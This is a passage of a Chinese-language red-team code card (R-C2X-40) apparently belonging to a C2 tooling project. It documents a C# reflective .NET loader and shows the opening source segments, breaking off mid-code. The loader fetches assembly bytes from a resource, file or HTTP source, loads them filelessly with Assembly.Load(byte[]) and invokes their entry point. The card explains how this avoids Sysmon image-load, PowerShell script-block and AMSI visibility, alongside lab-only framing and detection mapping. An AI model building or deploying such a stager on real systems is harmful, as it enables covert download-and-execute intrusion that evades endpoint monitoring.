# .NET 反射加载器（R-C2X-40）
语言/运行时：C#（.NET Framework 4.8 / .NET 8） ｜ 平台与架构：Windows 10/11 x64（仅当前进程；自备隔离靶场） ｜ 依赖与版本：.NET Framework 4.8 内置 `mscorlib.dll`/`System.dll`，或 .NET SDK 10.0.16（`net10.0`，同一源码亦适配 `net8.0`）；无第三方包 ｜ 前提与权限：已授权隔离靶场、自备无害 .NET 程序集、当前用户运行权限；不需管理员、不跨进程、不写注册表与服务 ｜ 动作：四层占位符解析 → 嵌入资源/本地文件/回环 HTTP 读取程序集字节 → `Assembly.Load(byte[])` → 注册依赖解析回调 → `EntryPoint.Invoke` 或 `Activator.CreateInstance` 对照分支 → `--selftest` 只校验输入与入口元数据 → 注销回调、释放流并清空字节缓冲 ｜ 占位符：`<CONFIG_FILE>`、`<LOG_LEVEL>`、`<LOG_FILE>`、`<SOURCE>`、`<RESOURCE_NAME>`、`<PAYLOAD_PE>`、`<ASSEMBLY_URL>`、`<ENTRY_TYPE>`、`<ENTRY_METHOD>`、`<ENTRY_ARGS>`、`<MODE>` ｜ 证据状态：文档核对

## 用途与边界

本卡对应清单行 R-C2X-40，给出一个完整自包含、可直接编译的单文件 C# 加载器，用来在**当前进程**内验证 `.NET` 反射加载链的输入来源、入口调用方式与遥测留痕：配置合并 → 取字节 → `Assembly.Load(byte[])` → `AppDomain.CurrentDomain.AssemblyResolve`（或 .NET 6+ 的 `AssemblyLoadContext.Default.Resolving`）解析依赖 → `EntryPoint.Invoke` / `Activator.CreateInstance`。输入限定为**自备无害 .NET 程序集**（例如只向指定测试文件追加一行标记、只打印版本号的自编程序集），不提供真实载荷、真实 C2 地址、凭据、密钥、第三方规避部署步骤或把加载器送进他人进程的手段。

边界限定如下：

- 只在自有隔离靶场、自有测试虚拟机或自建进程内运行。不注入进程、不 patch `amsi.dll`/`ntdll.dll`、不关闭 ETW 或脚本块日志、不写注册表、服务与计划任务、不对第三方软件投毒、不伪造签名。
- 只存源码，不提交编译产物、样例程序集或二进制。嵌入资源分支需要构建时自行用 `/resource:` 或 `<EmbeddedResource>` 附加自备无害程序集；文件与 HTTP 分支的默认值仅指向回环或工作目录内的靶场路径。
- `--selftest` 只校验配置、输入字节的 PE/CLI 头与目标入口的 `MethodInfo` 元数据，不调用入口方法，也不做 `Activator.CreateInstance`。它不是安全沙箱：见下文「调用链关键约定与易错点」第 9 条关于模块初始化器的限定。
- 依赖解析回调只在当前进程内挂载，运行结束在 `finally` 注销；`Assembly.Load(byte[])` 创建的加载上下文在本进程生命周期内不可卸载，完整回滚方式是进程退出或恢复靶场快照。
- 占位符、四层注入优先级、JSON Lines 日志字段、退出码 0–4 与错误短码均按 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）；卡头、代码单元与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md)「代码卡」一节；写法与注释按 [写作规范](../../../../../项目文档/写作规范.md)。机制依据见 [托管代码执行：机制与源码拆解](../../../内存与执行环境/托管代码执行/机制与源码拆解.md) 与 [托管代码执行：检测映射](../../../内存与执行环境/托管代码执行/检测映射.md)，两者均为静态阅读与源码依据，本机未编译、未运行、未采集事件；本卡证据状态为「文档核对」，不写成「靶场实测」。
- 依赖按内存字典解析的进一步增强（含 `ReflectionTypeLoadException` 明细与 `AssemblyLoadContext.Load` 覆写）另由 R-C2X-167 覆盖，见 [RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md) 与 [代码卡 README](../README.md)；本卡只做单一程序集字节加载与资源名直接解析的基线实现。

## 调用链关键约定与易错点

1. **`Assembly.Load(byte[])` 把字节流加载进当前进程而不经磁盘文件；与 `Assembly.LoadFrom` 的差别**。`Assembly.Load(byte[])` 的参数是完整的 COFF/PE 映像字节，CLR 直接在内存中完成映射与元数据解析，不向文件系统发起文件打开或创建，因此不产生指向该程序集的 Sysmon 7（ImageLoad）或 11（FileCreate）事件；`Assembly.LoadFrom(path)` 与 `Assembly.LoadFile(path)` 以文件路径为输入，按文件路径加载并由 CLR 建立文件映射/缓存（`LoadFile` 还做路径规范化与同文件缓存），会留下路径线索，且 .NET Core 的 `LoadFromAssemblyPath` 要求绝对路径。上下文差别同样关键：.NET Framework 中 `Assembly.Load(byte[])` 被文档描述为「无上下文」加载，依赖不会像 load-from 上下文那样自动从同目录探测；.NET 6+ 中它每次新建一个名为 `Assembly.Load(byte[], ...)` 的**独立、不可收集** `AssemblyLoadContext`，依赖解析委托给 `AssemblyLoadContext.Default`，同一字节数组调用两次会得到两个 `Assembly` 实例与两套类型标识，互相赋值可能出现 `InvalidCastException`（见 [机制与源码拆解](../../../内存与执行环境/托管代码执行/机制与源码拆解.md) 2.3、6 节）。源码内 `Assembly.Load` 不做签名或来源校验，空数组、损坏 PE/CLI 头会抛 `BadImageFormatException`。

2. **`EntryPoint.Invoke` 的参数数组与 `TargetInvocationException` 解包**。`Assembly.EntryPoint` 返回托管入口 `MethodInfo`（可执行程序集为 `Main`；纯类库为 `null`，此时必须由 `<ENTRY_TYPE>`/`<ENTRY_METHOD>` 指定入口）。`MethodBase.Invoke(obj, parameters)` 的第二个参数是 `object[]`，**按形参位置逐个对应**，不是把命令行原样塞进去：无参 `static void Main()` 传 `new object[0]`（传 `null` 也可，但显式空数组更易判读）；`static int Main(string[] args)` 必须传 `new object[] { string[] }`，直接传 `new object[] { "a", "b" }` 会因形参个数不符抛 `ArgumentException`；`static void Main(string arg)` 传 `new object[] { arg }`。静态方法 `obj` 传 `null`，实例方法必须先有实例。被调方法抛出的任何异常都会被反射层包进 `TargetInvocationException`，真实异常在 `InnerException`；.NET Framework 4.8 没有 `BindingFlags.DoNotWrapExceptions`，所以两个运行时统一在 `catch (TargetInvocationException)` 中解包后再按异常类型映射退出码，不能只看外层异常类型。日志只记录解压后的异常类型名与截断短句，不记录载荷内容。

3. **`AppDomain.CurrentDomain.AssemblyResolve` 在依赖程序集缺失时的解析回调**。委托签名是 `Assembly ResolveEventHandler(object sender, ResolveEventArgs args)`，`args.Name` 为程序集显示名（如 `Name, Version=..., Culture=..., PublicKeyToken=...`），回调应先用 `new AssemblyName(args.Name).Name` 取简单名，再从嵌入资源或内存字典返回 `Assembly.Load(依赖字节)`；找不到必须返回 `null`，让 CLR 继续默认探测，不能抛异常（从回调抛出的异常会打断调用方加载链）。它只在默认绑定失败后触发，且是进程全局事件，必须在 `finally` 中用同一委托实例 `-=` 注销，否则回调闭包会长期持有资源映射。回调内部再次调用 `Assembly.Load(byte[])` 可能递归触发解析，代码用线程静态深度计数（上限 8）防止无限递归。注册时机应在主程序集 `Assembly.Load` 之前、注销时机应在入口调用完成之后：JIT 可能在入口方法执行到某条引用语句时才触发依赖加载。

4. **`Activator.CreateInstance` + 接口调用变体**。`--mode instance` 走对照分支：`asm.GetType(<ENTRY_TYPE>)` → `Activator.CreateInstance(type)`（要求公共无参构造；带参构造需要 `Activator.CreateInstance(type, args)`，本卡不实现任意构造注入）→ `type.GetMethod(<ENTRY_METHOD>, Public|NonPublic|Instance|Static)` → `method.Invoke(实例, 参数数组)`，实例实现 `IDisposable` 时在 `finally` 中释放。更常见的变体是宿主先定义一个接口 `ILabEntry`，被加载程序集实现它，再用 `ILabEntry e = (ILabEntry)Activator.CreateInstance(t); e.Run();` 调用；注意 `Assembly.Load(byte[])` 每次创建独立加载上下文，若接口类型同时编译进主程序集与被加载程序集，会出现「同一接口全名但类型标识不同」的 `InvalidCastException`，接口程序集必须只由宿主提供并被被加载程序集引用，或在 .NET 6+ 用可收集 ALC 的 `Load(AssemblyName)` 覆写显式返回宿主已加载的接口程序集。

5. **.NET Framework 4.8 与 .NET 6+ 在 `AssemblyLoadContext`/默认加载上下文的差异**。.NET Framework 只有 AppDomain 与 load / load-from / no-context 三种上下文概念，没有 `AssemblyLoadContext`，卸载隔离单元用 `AppDomain.Unload`；依赖兜底用 `AppDomain.CurrentDomain.AssemblyResolve`。.NET Core 3.0/.NET 5+ 引入 `AssemblyLoadContext`：默认上下文 `Default`（TPA 加载上下文，不可卸载）、可收集自定义 ALC 与 `Assembly.Load(byte[])` 隐式创建的 `IndividualAssemblyLoadContext`（不可收集、不可卸载）。`AppDomain.CurrentDomain.AssemblyResolve` 在 .NET 6+ 仍保留，但只在 ALC 的 `Load` 与 `Default.Resolving` 都未解析后作为最后兜底触发，推荐改挂 `AssemblyLoadContext.Default.Resolving`（签名 `Assembly Func<AssemblyLoadContext, AssemblyName>`）。因此本卡用 `#if CSKF_NETFX` 分支分别注册两个事件，共用同一个资源解析函数；若要在 .NET 6+ 完全隔离依赖，应改用自定义可收集 ALC 覆写 `Load(AssemblyName)` 并显式 `Unload()`，这属于 R-C2X-167 与 [机制与源码拆解](../../../内存与执行环境/托管代码执行/机制与源码拆解.md) 2.2–2.5 节的范围，本卡不混写两种上下文模型。

6. **`WebClient` 已过时，作为上游调用链对照与 `HttpClient` 替代说明**。清单行的上游形态是 `WebClient.DownloadData(url) → Assembly.Load(byte[]) → EntryPoint.Invoke`；`WebClient` 在 .NET Framework 4.8 可用且未标过时，但从 .NET 5/6 起被 `SYSLIB0014` 标记为过时，不推荐新代码使用。本卡在 `#if CSKF_NETFX || CSKF_LEGACY_WEBCLIENT` 分支保留 `WebClient.DownloadData` 以对照这条调用链（在 .NET 6+ 强制启用时用 `#pragma warning disable SYSLIB0014` 抑制过时告警，并设置 `Timeout`）；.NET 6+ 默认分支改用 `HttpClient` 的 `GetAsync(uri, HttpCompletionOption.ResponseHeadersRead)` 先读 `Content-Length`，再按 80 KiB 块流式读入并逐块校验上限，避免 `DownloadData` 一次性无界缓冲带来的内存放大。替代关系的要点是：`HttpClient` 只替换「取字节」这一段，`Assembly.Load(byte[])` 与反射调用不变；网络侧观测（DNS、TCP、HTTP 响应体中的 `MZ`/`PE` 头）也不因客户端类切换而消失。

7. **加载器自身混淆与 `Assembly.Load` 的可观测点**。加载器自身可被变量名改写、字符串拆分、资源名混淆或加壳，这些只改变静态特征，不改变 CLR 加载语义：`Assembly.Load(byte[])` 必然进入运行时 Loader 路径并产生 `Microsoft-Windows-DotNETRuntime` 的程序集/模块加载与 JIT 事件，入口方法首次执行时产生方法 JIT 事件。反过来，由 PowerShell 或 C# 宿主调用 `Assembly.Load(byte[])` 不经过脚本引擎编译，因此不产生 PowerShell 4104 脚本块日志；只有当载荷本身是 PowerShell 脚本块、或宿主用 `Add-Type`/`Invoke-Expression` 传入脚本文本时，4104/4103 才覆盖对应文本。AMSI 覆盖边界同理：AMSI 扫描的是调用方提交给反恶意软件提供程序的内容（脚本、脚本块等），不检查 CLR 已加载的内存程序集与 IL；`Add-Type` 源码与 `Assembly.Load(byte[])` 字节是否提交 AMSI 取决于宿主实现与版本，库内归档未核实（见 [托管代码执行：检测映射](../../../内存与执行环境/托管代码执行/检测映射.md) 2.4、4 节与 [AMSI 架构与绕过：检测映射](../../../终端检测机制深挖/AMSI架构与绕过/检测映射.md)）。因此「没有 4104、没有 AMSI 告警、没有落地 DLL」不能推断为没有执行，应以 .NET ETW 与进程/模块基线为主证据。

8. **ETW 关键词/事件号必须按目标版本核对；Sysmon 7 与脚本块日志的边界**。`Microsoft-Windows-DotNETRuntime` 的 provider GUID 为 `E13C0D23-CCBC-4E12-931B-D9CC2EEE27E4`（见 [05-dotnet-EventSource与运行时ETW发射](../../../终端检测机制深挖/ETW架构与绕过/拆解注释/05-dotnet-EventSource与运行时ETW发射.md) 第 6 节）；库内检测映射只按关键字类别记录 Loader（AssemblyLoad / ModuleLoad）、JIT（MethodJittingStarted）、Exception、Rundown，明确指出未保存清单、不写死事件 ID（[托管代码执行：检测映射](../../../内存与执行环境/托管代码执行/检测映射.md) 2.1 节）。常见清单中 Loader 关键字为 `0x4000`、AssemblyLoad/ModuleLoad 各有固定事件号，但 .NET Framework 4.8 与 .NET 6+ 的 `ClrEtwAll.man` 版本不同，**具体关键词与事件号须在目标主机用清单或 `wevtutil gp` 核对，本卡未核实，写卡时回填**。Sysmon 7 记录 OS 加载器映射的映像路径；由于内存字节加载不经过 OS 文件映射，预期无指向该程序集的 ImageLoad 事件（Sysmon 对 `.NET LoadFrom` 是否记 7 也需实测），但进程启动时的 `clr.dll`/`coreclr.dll`/`mscoree.dll` 与 Sysmon 1 命令行、3 网络连接、11 文件写入仍可见。PowerShell 4104 属于 `Microsoft-Windows-PowerShell/Operational`，需事先开启 ScriptBlock Logging；本卡是独立 C# 进程，通常不产生 4104。ETW 与 EventPipe 是并行通道，仅禁用 ETW 会话不等于运行时停发事件。

9. **`--selftest` 的精确边界**。它做三件事：按四层优先级合并并校验配置；读取输入字节并检查 `MZ`/`PE\0\0`/可选头数据目录第 14 项（CLR 头）/节表映射/`BSJB` 元数据签名；随后调用 `Assembly.Load(byte[])` 读取 `Assembly.EntryPoint` 或指定 `Type`/`MethodInfo` 的元数据（名称、是否静态、形参个数、声明类型）并输出日志。它**不调用** `EntryPoint.Invoke`，也不调用 `Activator.CreateInstance`。注意 `Assembly.Load` 本身不是零风险：.NET 5+ 支持模块初始化器（module initializer），其代码在程序集加载阶段即可能运行，因此 `--selftest` 的输入仍必须是自备无害程序集；若需绝对不进入 CLR，只保留上述静态 PE/CLI 检查即可（代码中的 `CheckPeCliHeader` 已独立实现），不加载程序集。

## 配置占位符与日志

四层注入优先级按 D02 第 3.2 节：`命令行参数 > CSKF_* 环境变量 > JSON 配置文件字段 <name> > 编译期默认宏 CSKF_<NAME>_DEFAULT`。`<CONFIG_FILE>` 入口本身按 `--config > CSKF_CONFIG > CSKF_CONFIG_DEFAULT > ./cskf.json` 解析；显式指定但文件不存在或缺值按 `E_ARG`（退出码 1）。JSON 顶层必须是 UTF-8 无 BOM 对象，语法错误、重复键或顶层非对象按 `E_JSON`（退出码 3），未知字段在 `WARN` 记一次且不打印字段值。

| 占位符 | 类型与默认值 | JSON 字段 | 环境变量 | 命令行参数 | 用途与约束 |
| --- | --- | --- | --- | --- | --- |
| `<CONFIG_FILE>` | path，`./cskf.json` | —（入口） | `CSKF_CONFIG` | `--config` | 配置文件路径，≤260 字符；显式指定且不存在报 `E_ARG` |
| `<LOG_LEVEL>` | enum，`INFO` | `log_level` | `CSKF_LOG_LEVEL` | `--log-level` | `DEBUG`/`INFO`/`WARN`/`ERROR` |
| `<LOG_FILE>` | path，`""` | `log_file` | `CSKF_LOG_FILE` | `--log-file` | 可选；非空时同时以 UTF-8 无 BOM 追加写该文件，默认只写 `stderr` |
| `<SOURCE>` | enum，`resource` | `source` | `CSKF_SOURCE` | `--source` | `resource`/`file`/`http` |
| `<RESOURCE_NAME>` | string，`CSKF.Embedded.Assembly` | `resource_name` | `CSKF_RESOURCE_NAME` | `--resource-name` | 嵌入资源全名；可用右端 `.dll`/`.exe` 段做依赖简单名匹配 |
| `<PAYLOAD_PE>` | path，`./payload/demo.exe` | `payload_pe` | `CSKF_PAYLOAD_PE` | `--payload-file` | 自备无害托管 PE，≤64 MiB；相对路径不得含 `..` 越出工作目录 |
| `<ASSEMBLY_URL>` | url，`""` | `assembly_url` | `CSKF_ASSEMBLY_URL` | `--assembly-url` | `--source http` 必填；仅允许 `http(s)://` 且主机为回环或私网，不含 `user:pass@` |
| `<ENTRY_TYPE>` | string，`""` | `entry_type` | `CSKF_ENTRY_TYPE` | `--entry-type` | 指定入口类型全名；`--mode instance` 必填；留空则用 `Assembly.EntryPoint` |
| `<ENTRY_METHOD>` | string，`""` | `entry_method` | `CSKF_ENTRY_METHOD` | `--entry-method` | 指定入口方法名；`--mode instance` 必填；未指定时取类型静态入口 |
| `<ENTRY_ARGS>` | string，`""` | `entry_args` | `CSKF_ENTRY_ARGS` | `--entry-args` | 传给入口的靶场参数；`;` 分隔构造 `string[]`，或作单个 `string` |
| `<MODE>` | enum，`entrypoint` | `mode` | `CSKF_MODE` | `--mode` | `entrypoint`（`Assembly.EntryPoint.Invoke`）/ `instance`（`Activator.CreateInstance` 对照） |

其中 `<SOURCE>`、`<RESOURCE_NAME>`、`<ASSEMBLY_URL>`、`<ENTRY_TYPE>`、`<ENTRY_METHOD>`、`<ENTRY_ARGS>`、`<MODE>` 为本卡扩展占位符，R-C2X-D02 第 2 节固定表尚未登记，合并时由维护者补登并同步 D18 术语表；`<CONFIG_FILE>`、`<LOG_LEVEL>`、`<LOG_FILE>`、`<PAYLOAD_PE>` 已在 D02 第 2.4 节登记。配置示例只放回环与靶场路径，不含真实地址、令牌或凭据：

```json
{
  "log_level": "INFO",
  "source": "resource",
  "resource_name": "CSKF.Embedded.Assembly",
  "payload_pe": "./payload/demo.exe",
  "assembly_url": "http://127.0.0.1:8080/lab/demo.dll",
  "entry_type": "",
  "entry_method": "",
  "entry_args": "",
  "mode": "entrypoint"
}
```
条件：仅作字段与格式示例，配置只放回环与靶场路径，不含真实地址、令牌或凭据；实际使用时按四层优先级注入自备无害程序集与本地测试路径，用完删除，不提交入库。
检测/噪声：读取配置文件本身不产生系统遥测；未知字段只在 `WARN` 记一次计数，不打印字段名与字段值。

退出码取 D02 第 5.1 节分类值 `0`–`4`，进程退出码与日志 `rc` 数值一致，短码用 `err` 字符串传递：

| 退出码 | 短码 | 本卡触发条件 |
| --- | --- | --- |
| 0 | `E_OK` | 配置与输入校验通过；正常模式入口调用返回，或 `--selftest` 元数据校验完成 |
| 1 | `E_ARG` / `E_NOT_FOUND` | 未知参数或缺值、枚举/URL/路径非法、显式配置文件不存在、入口类型/方法或资源名不存在、`TargetInvocationException` 解包后为 `TypeLoadException`/`MissingMethodException`/`FileNotFoundException` |
| 2 | `E_NET` / `E_TIMEOUT` / `E_INTERNAL` | HTTP 连接被拒/DNS 失败/重置、请求超时、解包后为意外运行时异常或未分类异常 |
| 3 | `E_JSON` / `E_VERIFY` | JSON 语法错误、非 UTF-8、BOM、重复键、顶层非对象、字段类型不符、PE/CLI 头非法、`BadImageFormatException`/`FileLoadException`、入口形参签名不受支持 |
| 4 | `E_PERM` | 打开本地文件、写入 `<LOG_FILE>` 或执行入口时被拒（`UnauthorizedAccessException`）；文件/目录访问拒绝按异常类型归入 1（`E_NOT_FOUND`）或 4 |

日志写到 `stderr`（可选同步追加 `<LOG_FILE>`），每行为 UTF-8 无 BOM 的 JSON Lines，行尾 `\n`，单条 ≤4 KiB；固定字段每行必出，可选字段不适用时省略，不写 `null`。脱敏按 D02 第 4.3 节：载荷只记字节数和 SHA-256 前 8 位十六进制，不打印程序集内容；`remote_addr` 只记 `IP:端口`；异常消息截断到 256 字符并去掉换行。

| 字段 | 类型 | 含义 |
| --- | --- | --- |
| `ts` | string | RFC 3339 UTC 毫秒时间戳，带 `Z` |
| `level` | string | `DEBUG`/`INFO`/`WARN`/`ERROR`，按 `<LOG_LEVEL>` 过滤 |
| `component` | string | 固定 `dotnet-loader` |
| `event` | string | 小写点分事件名，如 `config.merged`、`bytes.read`、`assembly.loaded`、`resolve.hit`、`entry.invoked`、`selftest.metadata` |
| `session_id` | string | 固定 `""`（本卡无会话上下文） |
| `task_id` | string | 固定 `""` |
| `rc` | integer | 本条事件结果码，`0`–`4` |
| `msg` | string | 单行短句，≤256 字符 |
| `err` | string | 可选，短码加简短原因 |
| `remote_addr` | string | 可选，仅 `IP:端口` |
| `bytes` | integer | 可选，本次读取的实际字节数 |
| `duration_ms` | integer | 可选，非负整数 |

示例（示意结构，不含真实输入）：

```jsonl
{"ts":"2026-12-22T08:00:00.123Z","level":"INFO","component":"dotnet-loader","event":"bytes.read","session_id":"","task_id":"","rc":0,"msg":"assembly bytes read from embedded resource","bytes":4096}
{"ts":"2026-12-22T08:00:00.140Z","level":"INFO","component":"dotnet-loader","event":"assembly.loaded","session_id":"","task_id":"","rc":0,"msg":"Assembly.Load(byte[]) returned metadata: sha256[0:8]=00000000"}
```
条件：仅作格式与字段示例，不写真实主机、路径、地址与运行记录；需要留存时由调用方重定向到受控文件，用完删除，不提交入库。
检测/噪声：日志是本程序自产记录，不是系统遥测；载荷只记字节数与 SHA-256 前 8 位十六进制，不打印程序集内容。

构建：`csc /nologo /target:exe /define:CSKF_NETFX /out:DotNet反射加载器.exe DotNet反射加载器.cs`（.NET Framework 4.8 `csc` 4.8.x，`mscorlib.dll`/`System.dll` 内置；资源分支追加 `/resource:"CSKF.Embedded.Assembly,<自备无害程序集路径>"`）；或 `dotnet new console -n CskfLoader -f net10.0 && cp DotNet反射加载器.cs CskfLoader/Program.cs && dotnet build CskfLoader -c Release`（.NET SDK 10.0.16，`net10.0`；加 `/p:DefineConstants=CSKF_LEGACY_WEBCLIENT` 可对照 `WebClient.DownloadData`）；编译产物与样例程序集不入库。

## 代码单元

源码按职责分为 15 段，下方每段依次给出解析、代码块与条件/检测说明；各段按源码顺序拼合（去掉各块首行段标注注释）即得 `DotNet反射加载器.cs`。

### 1. 文件头、编译期开关、全局状态与配置载体

本段给出 `DotNet反射加载器.cs` 的条件编译开关、命名空间与 `Program` 类的全局状态：64 MiB 字节上限、日志阈值、资源索引与跨运行时统一的依赖回调委托类型，以及承载四层合并结果的 `Config` 载体。它不执行任何加载或系统调用，只提供编译前提与共享状态；编译期宏值由后续 `BuildMacroDefaults` 收集为最低优先级配置层。

```csharp
// DotNet反射加载器.cs 第 1/15 段：文件头、编译期开关、全局状态与配置载体
// ============================================================================
// R-C2X-40 .NET 反射加载器（单文件、自包含、无第三方依赖）
// 用途：在自有隔离靶场的当前进程内验证「取托管程序集字节 → Assembly.Load(byte[])
//       → 依赖解析回调 → EntryPoint.Invoke / Activator.CreateInstance」调用链，
//       以及 --selftest 只校验输入与入口元数据的只读分支。
// 输入：自备无害 .NET 程序集，来源为嵌入资源、本地文件或回环 HTTP（三选一）。
// 输出：stderr 的 JSON Lines 日志（D02 字段）；进程退出码 0-4。
// 编译：.NET Framework 4.8 用 csc /define:CSKF_NETFX；.NET 6+ 默认 HttpClient +
//       AssemblyLoadContext.Default.Resolving，/define:CSKF_LEGACY_WEBCLIENT 可对照 WebClient。
// 边界：仅当前进程、仅自备无害程序集；不跨进程、不落盘 DLL、不写注册表与服务、
//       不改 AMSI/ETW；资源名、路径与 URL 运行时注入，不硬编码真实资产与凭据。
// 语法：C# 5 子集，旧版 .NET Framework csc 与新版 SDK 均可直接编译。
// ============================================================================
// 条件编译：.NET Framework 4.8 用 WebClient 与 AppDomain.AssemblyResolve；否则用 HttpClient 与 AssemblyLoadContext。
#if CSKF_NETFX
using System.Net;                     // WebClient.DownloadData（.NET Framework 4.8）
#else
using System.Net.Http;                // HttpClient（.NET 6+ 推荐替代）
using System.Runtime.Loader;          // AssemblyLoadContext（.NET Core/5+）
#endif
// 公共 BCL 命名空间：反射加载、SHA-256 脱敏摘要、UTF-8/JSON 文本处理、正则与线程静态计数。
using System;
using System.Collections.Generic;
using System.Globalization;
using System.IO;
using System.Reflection;
using System.Security.Cryptography;
using System.Text;
using System.Text.RegularExpressions;
using System.Threading;

// 独立命名空间，避免与宿主进程或自备测试程序集的类型名冲突。
namespace Cskf.Lab.DotNetLoader
{
    // Program：单文件加载器主类，用途是在当前进程内验证「取程序集字节 → Assembly.Load(byte[]) → 依赖解析 → 入口调用」调用链。
    // 入口为 Main(string[])，输出为 stderr JSON Lines 日志与 D02 退出码 0-4；所有状态均为进程级静态字段。
    // 失败分支按异常类型归一：参数/入口缺失 1、网络/未分类 2、JSON/PE/签名 3、权限 4；Main 的 finally 注销解析回调并清空资源索引。
    internal static class Program
    {
        // 与 D02 <PAYLOAD_PE> 一致的上限；HTTP 流式读取时逐块校验，避免无界缓冲。
        // 三条来源分支共用同一上限，超过即抛 InvalidDataException（E_VERIFY，退出 3），不交给 Assembly.Load。
        private const long MaxAssemblyBytes = 64L * 1024L * 1024L;
        // D02 固定日志组件名，每行 JSON 必出。
        private const string ComponentName = "dotnet-loader";
        // 线程静态重入计数上限：依赖内部再次 Assembly.Load(byte[]) 可能递归触发解析，超过 8 层即放弃。
        private const int MaxResolveDepth = 8;          // 依赖回调重入上限
        // [ThreadStatic] 使每个线程独立计数，避免多线程回调节流相互干扰。
        [ThreadStatic] private static int _resolveDepth;
        // 全局日志阈值：0=DEBUG、1=INFO、2=WARN、3=ERROR；配置合并完成后由 LevelToThreshold 覆盖。
        private static int _logThreshold = 1;           // DEBUG=0, INFO=1, WARN=2, ERROR=3
        // 空串时完全禁用文件日志，仅在 stderr 输出，避免产生额外文件痕迹。
        private static string _logFilePath = "";        // 四层合并后的 <LOG_FILE>，空则只写 stderr
        // 嵌入资源名与简单名的内存索引；Main 的 finally 清空并置 null，避免回调闭包长期持有。
        private static Dictionary<string, string> _resourceIndex;
// 条件编译下两类委托均保存为静态字段，供 Main 的 finally 用同一实例精确注销。
#if CSKF_NETFX
        private static ResolveEventHandler _resolveHandler;   // 同一委托实例用于 += 与 -=
#else
        private static Func<AssemblyLoadContext, AssemblyName, Assembly> _resolveHandler;
#endif
        // 编译期默认宏表（D02 四层合并最低层）。宏值须是 C# 字符串字面量，
        // 如 /define:CSKF_PAYLOAD_DEFAULT="\"./payload/demo.exe\""；未定义则退回内置靶场默认。
        // 最低优先级配置层：仅收录编译期已定义的 CSKF_*_DEFAULT 宏，由 BuildMacroDefaults 构造。
        private static readonly Dictionary<string, string> MacroDefaults = BuildMacroDefaults();

        // Config：四层合并后的运行选项载体，字段默认值对应卡头占位符的靶场占位值。
        // 所有字符串字段在 TryLoadConfig 末尾统一做长度、枚举与路径约束校验；Selftest/Help 来自命令行开关。
        private sealed class Config
        {
            public string LogLevel = "INFO", LogFile = "";
            public string Source = "resource", ResourceName = "CSKF.Embedded.Assembly";
            public string PayloadPe = "./payload/demo.exe", AssemblyUrl = "";
            public string EntryType = "", EntryMethod = "", EntryArgs = "", Mode = "entrypoint";
            // Selftest 只校验输入与入口元数据；Help 触发用法打印并退出 0。
            public bool Selftest, Help;
        }
```
条件：见卡头前提；本段另需 `.NET Framework 4.8`（`/define:CSKF_NETFX`）或 .NET 6+ 运行时，`CSKF_*_DEFAULT` 宏须为 C# 字符串字面量。
检测/噪声：无独立行为，随主流程（Main 入口与主流程编排）触发；本段只有编译开关、常量与字段声明，运行时不产生文件、进程或网络事件。

### 2. Main 入口与主流程编排

`Main` 先调用 `TryLoadConfig` 合并配置并设置日志阈值，再注册依赖解析回调、按 `<SOURCE>` 取程序集字节；随后分派 `--selftest` 只读元数据校验，或调用 `Assembly.Load(byte[])` 与 `InvokeEntry` 完成入口执行。输入为命令行数组，输出为 D02 退出码 0–4：配置错误 1、JSON/PE 校验失败 3、网络或未分类异常 2、权限拒绝 4；`finally` 无条件注销回调并清空资源索引。

```csharp
// DotNet反射加载器.cs 第 2/15 段：Main 入口与主流程编排
        // Main：程序唯一入口，编排四层配置合并 → 日志阈值设定 → 依赖回调注册 → 字节读取 → 自检或反射加载与入口调用。
        // 输入 rawArgs 为命令行参数数组；输出为进程退出码 0-4，同时通过 Log 写 stderr 与可选 <LOG_FILE>。
        // 失败分支：配置错误返回 1，Assembly.Load 或入口调用异常经 LogAndExit 按类型映射，未预期异常由 loader.failed 兜底为 2；finally 注销回调并清空资源索引。
        private static int Main(string[] rawArgs)
        {
            // 以 Config 内置占位默认作为合并起点，所有最终值由 TryLoadConfig 覆盖。
            Config cfg = new Config();
            // 外层 try 兜底所有未预期异常，避免未捕获异常导致非 D02 退出码。
            try
            {
                // err 接收配置阶段的短码与原因文本。
                string err;
                // 配置合并失败时记 config.invalid 并退出 1，此时尚未读输入、未注册回调。
                if (!TryLoadConfig(rawArgs, cfg, out err))
                { Log("ERROR", "config.invalid", 1, "configuration rejected", err, null, null, null); return 1; }
                // 按合并后的 <LOG_LEVEL> 调整全局日志阈值，使本行之后日志按级别过滤。
                _logThreshold = LevelToThreshold(cfg.LogLevel);
                // 保存可选日志文件路径供 Log 追加写入。
                _logFilePath = cfg.LogFile;
                // 记录合并完成事件，仅含路径与选项摘要，不打印配置原文与凭据。
                Log("INFO", "config.merged", 0, "configuration merged", null, null, null, null);
                // --help 只打印用法退出 0，不校验业务字段也不触碰进程外资源。
                if (cfg.Help) { PrintHelp(); return 0; }

                // 依赖回调必须在主程序集加载和入口调用之前挂上：JIT 可能在入口执行中途才解析依赖。
                // 注册当前进程的依赖解析回调并建立资源名索引。
                RegisterResolveHandler(cfg);
                // remoteAddr 由 FetchHttp 填为 IP:端口，供后续日志脱敏引用。
                string remoteAddr;
                // 按 <SOURCE> 读取非空且 ≤64 MiB 的托管程序集字节；失败异常由外层 catch 归一。
                byte[] imageBytes = ReadAssemblyBytes(cfg, out remoteAddr);

                // --selftest 只校验输入与入口元数据，绝不调用 EntryPoint.Invoke 或 Activator.CreateInstance。
                // 分派离线自检分支，其退出码直接透传。
                if (cfg.Selftest) return RunSelftest(imageBytes, cfg);

                // Assembly.Load(byte[]) 把 COFF/PE 字节直接加载进当前进程，不经 OS 文件映射，
                // 因此不产生指向被加载程序集的文件路径或 Sysmon 7 ImageLoad；
                // 与 Assembly.LoadFrom(path) 的按路径加载及 .NET 6+ 独立不可收集 ALC 语义不同。
                // 记录加载耗时起点，用于 assembly.loaded 的 duration_ms。
                long t0 = NowTicks();
                // 保存加载返回的 Assembly 元数据句柄。
                Assembly asm;
                // 以完整 PE 字节数组加载；空数组或损坏头会抛 BadImageFormatException 等。
                try { asm = Assembly.Load(imageBytes); }
                // 加载失败统一解包并按异常类型映射退出码，不进入入口调用。
                catch (Exception ex)
                // assembly.loaded 只记录简单名、SHA-256 前 8 位、字节数与耗时，不写程序集内容。
                { return LogAndExit("assembly.load.failed", "Assembly.Load(byte[]) failed",
                    ex, remoteAddr, imageBytes.Length, ElapsedMs(t0)); }
                Log("INFO", "assembly.loaded", 0,
                    "Assembly.Load(byte[]) returned metadata: " + SafeAssemblyName(asm) +
